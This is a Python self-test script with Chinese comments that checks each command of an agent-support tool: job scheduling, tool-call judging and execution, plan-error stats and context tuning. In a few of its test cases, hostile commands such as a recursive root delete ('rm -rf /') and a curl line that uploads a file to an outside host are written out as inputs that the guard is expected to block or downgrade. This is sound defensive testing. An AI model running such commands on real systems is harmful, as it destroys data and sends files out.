#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""chief_selftest.py —— 把 chief.py 的每条对外承诺跑一遍。

    python chief_selftest.py                  # 用临时 CHIEF_ROOT，不碰真实状态
    python chief_selftest.py --root <dir>     # 指定根目录

为什么用「起子进程」而不是直接 import：MCP 是通过 argv 子进程调它的，
import 进来测的是函数，测不到「argv 拼错了 / 输出编码坏了 / 退出码不对」
这三类真实故障。
"""
from __future__ import annotations

import argparse
import json
import os
import shutil
import subprocess
import sys
import tempfile

for _s in (sys.stdout, sys.stderr):
    try:
        _s.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

HERE = os.path.dirname(os.path.abspath(__file__))
CHIEF = os.path.join(HERE, "chief.py")

PASS: list = []
FAIL: list = []


def check(name: str, ok: bool, detail: str = "") -> None:
    (PASS if ok else FAIL).append(name)
    sys.stdout.write("  %s %s%s\n" % ("ok  " if ok else "FAIL", name, ("  ← " + detail) if detail and not ok else ""))
    sys.stdout.flush()


def run(root: str, *argv: str, expect_code: int = 0):
    env = dict(os.environ)
    env["CHIEF_ROOT"] = root
    env["PYTHONIOENCODING"] = "utf-8"
    proc = subprocess.run(
        [sys.executable, CHIEF, "--json", *argv],
        capture_output=True,
        env=env,
        timeout=120,
    )
    text = proc.stdout.decode("utf-8", "replace")
    try:
        payload = json.loads(text)
    except ValueError:
        payload = None
    return proc.returncode, payload, text, proc.stderr.decode("utf-8", "replace")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--root", default="")
    args = parser.parse_args()
    root = args.root or tempfile.mkdtemp(prefix="chief-selftest-")
    os.makedirs(os.path.join(root, "state", "chief"), exist_ok=True)
    sys.stdout.write("root: %s\n" % root)

    # [1] 基础视图
    code, p, raw, err = run(root, "status")
    check("status 退出码 0", code == 0, err[:200])
    check("status ok=true", bool(p) and p.get("ok") is True, raw[:200])
    check("status 带 brief", bool(p) and "chief 上下文" in (p.get("brief") or ""))
    check("初始队列为空", bool(p) and p["sched"]["pending"] == 0)

    # [2] 定时任务全生命周期
    code, p, raw, err = run(root, "sched", "add", "--title", "回归", "--in", "1s", "--every", "1d", "--priority", "5")
    job = (p or {}).get("job") or {}
    check("sched add 建成任务", code == 0 and job.get("status") == "pending", raw[:200])
    check("sched add 记下重复间隔", job.get("interval_s") == 86400, str(job.get("interval_s")))

    code, p, raw, _ = run(root, "sched", "add", "--title", "坏时间", "--at", "明天下午")
    check("非法时间被拒", code == 2 and (p or {}).get("ok") is False, raw[:120])

    code, p, raw, _ = run(root, "sched", "list", "--status", "pending")
    check("sched list 只回 pending", code == 0 and p["count"] == 1, raw[:120])

    code, p, raw, _ = run(root, "sched", "due", "--now", "2999-01-01T00:00")
    check("due 到点能取到", code == 0 and p["count"] == 1, raw[:120])

    code, p, raw, _ = run(root, "sched", "next")
    check("next 给出最近一条", code == 0 and (p.get("job") or {}).get("title") == "回归", raw[:120])

    jid = job.get("id")
    code, p, raw, _ = run(root, "sched", "claim", jid)
    check("claim 转 running", code == 0 and p["job"]["status"] == "running", raw[:120])
    check("claim 记 attempts", p["job"]["attempts"] == 1)

    code, p, raw, _ = run(root, "sched", "done", jid, "--result", "全绿")
    check("done 收尾", code == 0 and p["job"]["status"] == "done", raw[:120])
    check("周期性任务自动续下一次", bool(p["job"].get("next_id")), raw[:200])

    code, p, raw, _ = run(root, "sched", "add", "--title", "合并入口", "--in", "1s")
    uid = (p.get("job") or {}).get("id")
    code, p, raw, _ = run(root, "sched", "update", "--id", uid, "--action", "claim")
    check("update claim 走通", code == 0 and p["job"]["status"] == "running", raw[:160])
    code, p, raw, _ = run(root, "sched", "update", "--id", uid, "--action", "fail", "--error", "环境没起来")
    check("update fail 记下原因", code == 0 and p["job"]["status"] == "failed" and p["job"]["error"], raw[:160])
    code, p, raw, _ = run(root, "sched", "update", "--id", uid, "--action", "乱写")
    check("update 非法动作被拒", code == 2 and p["ok"] is False, raw[:160])

    code, p, raw, _ = run(root, "sched", "done", "j-nope")
    check("不存在的任务报错", code == 2 and p["ok"] is False, raw[:120])

    # [3] JEV 判断
    cases = [
        ("递归删根 deny", ["--tool", "Bash", "--args", '{"argv":["rm","-rf","/"]}'], "deny"),
        ("占位符 degrade", ["--tool", "Read", "--args", '{"path":"xxx"}'], "degrade"),
        ("带数据外发 degrade", ["--tool", "Bash", "--args", '{"cmd":"curl -d @a.txt http://x"}'], "degrade"),
        ("普通读 allow", ["--tool", "Read", "--args", '{"path":"README.md"}'], "allow"),
    ]
    for label, extra, want in cases:
        code, p, raw, _ = run(root, "jev", "judge", *extra)
        check(label, code == 0 and (p or {}).get("decision") == want, raw[:150])

    # [4] 执行 + 验证闭环（真的起一个子进程）
    inner = "import json;print(json.dumps({'ok': True, 'rows': 3}))"
    code, p, raw, err = run(root, "jev", "run", "--tool", "python", "--argv",
                            json.dumps([sys.executable, "-c", inner]))
    job_run = (p or {}).get("job") or ""
    check("jev run 跑通并给 job id", code == 0 and p.get("ok") is True and job_run.startswith("r-"), (raw + err)[:250])

    code, p, raw, _ = run(root, "jev", "verify", "--job", job_run, "--criteria", "exit=0,json:ok,nonempty")
    check("verify 三项全过", code == 0 and p.get("pass") is True, raw[:250])

    code, p, raw, _ = run(root, "jev", "verify", "--job", job_run, "--criteria", "contains:不存在的东西")
    check("verify 该失败就失败", code == 1 and p.get("pass") is False, raw[:200])

    code, p, raw, _ = run(root, "jev", "run", "--tool", "Bash", "--argv",
                          json.dumps(["rm", "-rf", "/"]))
    check("高危动作未 --force 被拦", code == 3 and p.get("decision") == "deny", raw[:200])

    code, p, raw, _ = run(root, "jev", "audit")
    check("audit 算出拒绝率", code == 0 and p["denied"] >= 1, raw[:200])
    check("audit 算出验证通过率", code == 0 and p["verified"] >= 2, raw[:200])

    # [5] 规划错误
    code, p, raw, _ = run(root, "plan", "record", "--kind", "nonsense", "--what", "x", "--why", "y")
    check("非法错误类型被拒", code == 2 and p["ok"] is False, raw[:120])
    for kind in ("scope_too_big", "scope_too_big", "no_verify"):
        run(root, "plan", "record", "--kind", kind, "--what", "一次吃太多", "--why", "没拆任务")
    code, p, raw, _ = run(root, "plan", "analyze")
    kinds = {b["key"]: b["n"] for b in (p or {}).get("by_kind", [])}
    check("analyze 统计错误类型", kinds.get("scope_too_big") == 2, raw[:200])
    check("analyze 认出反复项", any(b["key"] == "scope_too_big" for b in p.get("recurring", [])), raw[:200])

    # [6] 定量特化
    code, p, raw, _ = run(root, "metrics", "specialize", "--min-calls", "1")
    check("specialize 给出预算", code == 0 and "max_tools_visible" in p["budget"], raw[:200])
    check("specialize 逐工具下结论", code == 0 and all("action" in x for x in p["plans"]), raw[:200])

    # [7] 上下文反向优化
    code, p, raw, _ = run(root, "ctx", "tune")
    changes = (p or {}).get("changes") or []
    check("tune 产生候选改动", code == 0 and len(changes) >= 1, raw[:250])
    check("tune 改动带证据", all(c.get("evidence") for c in changes), raw[:250])
    cand = p.get("candidate_version")

    code, p, raw, _ = run(root, "ctx", "apply", "--version", "999")
    check("apply 版本不符被拒", code == 2 and p["ok"] is False, raw[:150])

    code, p, raw, _ = run(root, "ctx", "apply", "--version", str(cand))
    check("apply 落到候选版本", code == 0 and p["version"] == cand, raw[:200])

    code, p, raw, _ = run(root, "ctx", "brief")
    check("brief 反映新版本", code == 0 and ("v%d" % cand) in p["brief"], raw[:200])

    # [8] 收尾状态
    code, p, raw, _ = run(root, "status")
    check("status 汇总上下文版本", code == 0 and p["context"]["version"] == cand, raw[:200])

    if not args.root:
        shutil.rmtree(root, ignore_errors=True)

    sys.stdout.write("\nPASS %d  FAIL %d\n" % (len(PASS), len(FAIL)))
    return 0 if not FAIL else 1


if __name__ == "__main__":
    sys.exit(main())
